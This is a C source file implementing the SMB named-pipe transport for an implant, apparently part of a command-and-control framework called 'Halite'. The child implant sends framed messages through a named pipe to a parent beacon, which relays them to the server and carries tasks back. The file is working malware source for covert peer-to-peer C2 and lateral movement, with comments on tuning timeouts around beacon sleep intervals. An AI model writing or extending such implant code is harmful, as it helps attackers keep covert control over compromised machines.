/* SMB child transport: one named-pipe connection per complete Halite frame.
 * There is deliberately no HTTP envelope and no HTTP fallback. */
#include "transport_smb.h"

#include "pic_api.h"
#include "pic_alloc.h"
#include "profile.h"
#include "smb.h"
#include "util.h"
#include "wire.h"

#include <string.h>

/* The parent only carries a child's response back when ITS beacon wakes and
 * relays the queued frame. A 30s read timeout raced ordinary parent sleep
 * intervals: the server had already marked the task dispatched, but the child
 * closed the pipe before the relayed response arrived and the task stayed
 * stuck in 'dispatched'. Wait as long as the parent-side pivot reader does;
 * connect/write keep the shorter network timeout. */
#define SMB_RESPONSE_TIMEOUT_MS 120000

static int smb_post(const implant_config *cfg, const void *body,
                    size_t body_len, const char *agent_key,
                    transport_response *resp)
{
    (void)agent_key; /* identity is already in the Halite frame */
    if (!cfg || !body || !resp || !cfg->host[0] ||
        HALITE_PROFILE_CRYPT_PRESENT) {
        /* The parent relay currently consumes plaintext frames. Refuse a
         * crypt-shaped profile rather than silently changing the wire. */
        debug_log("smb: invalid pipe path or unsupported crypt profile");
        return -1;
    }

    HANDLE pipe = smb_open_client(cfg->host, IMPLANT_NET_TIMEOUT);
    if (pipe == INVALID_HANDLE_VALUE) {
        debug_log("smb: cannot open pipe '%s' (error %lu)", cfg->host,
                  (unsigned long)api.GetLastError());
        return -1;
    }

    int rc = -1;
    transport_response out = {0, NULL, 0};
    if (smb_write_all(pipe, body, body_len, IMPLANT_NET_TIMEOUT, NULL) != 0) {
        debug_log("smb: frame write failed (error %lu)",
                  (unsigned long)api.GetLastError());
        smb_close_client(pipe);
        *resp = out;
        return -1;
    }

    unsigned char header[WIRE_HEADER_LEN];
    if (smb_read_exact(pipe, header, sizeof(header),
                       SMB_RESPONSE_TIMEOUT_MS, NULL) != 0) {
        debug_log("smb: response header read failed (error %lu)",
                  (unsigned long)api.GetLastError());
    } else if (header[0] != WIRE_MAGIC_0 || header[1] != WIRE_MAGIC_1 ||
               header[2] != WIRE_MAGIC_2 || header[3] != WIRE_VERSION) {
        debug_log("smb: response has bad magic/version");
    } else {
        uint32_t response_len = (uint32_t)header[5] |
                                ((uint32_t)header[6] << 8) |
                                ((uint32_t)header[7] << 16) |
                                ((uint32_t)header[8] << 24);
        if (response_len > IMPLANT_MAX_RESPONSE) {
            debug_log("smb: response too large (%u bytes)", response_len);
        } else {
            size_t total = WIRE_HEADER_LEN + (size_t)response_len;
            char *frame = (char *)xmalloc(total + 1);
            if (!frame) {
                debug_log("smb: out of memory for response frame");
            } else {
                memcpy(frame, header, WIRE_HEADER_LEN);
                if (response_len &&
                    smb_read_exact(pipe, frame + WIRE_HEADER_LEN, response_len,
                                   SMB_RESPONSE_TIMEOUT_MS, NULL) != 0) {
                    debug_log("smb: response body read failed (error %lu)",
                              (unsigned long)api.GetLastError());
                    xfree(frame);
                } else {
                    frame[total] = '\0';
                    out.status = 200;
                    out.body = frame;
                    out.body_len = total;
                    rc = 0;
                }
            }
        }
    }

    /* All overlapped operations have been drained by the helpers. */
    smb_close_client(pipe);
    *resp = out;
    return rc;
}

static void smb_free_response(transport_response *resp)
{
    if (resp) {
        xfree(resp->body);
        resp->body = NULL;
        resp->body_len = 0;
        resp->status = 0;
    }
}

static size_t smb_request_limit(void)
{
    return 0; /* same complete-frame budget as raw TCP */
}

const implant_transport transport_smb = {
    .name            = "smb",
    .init            = NULL, /* named pipes do not need Winsock */
    .post            = smb_post,
    .free_response   = smb_free_response,
    .request_limit   = smb_request_limit,
};
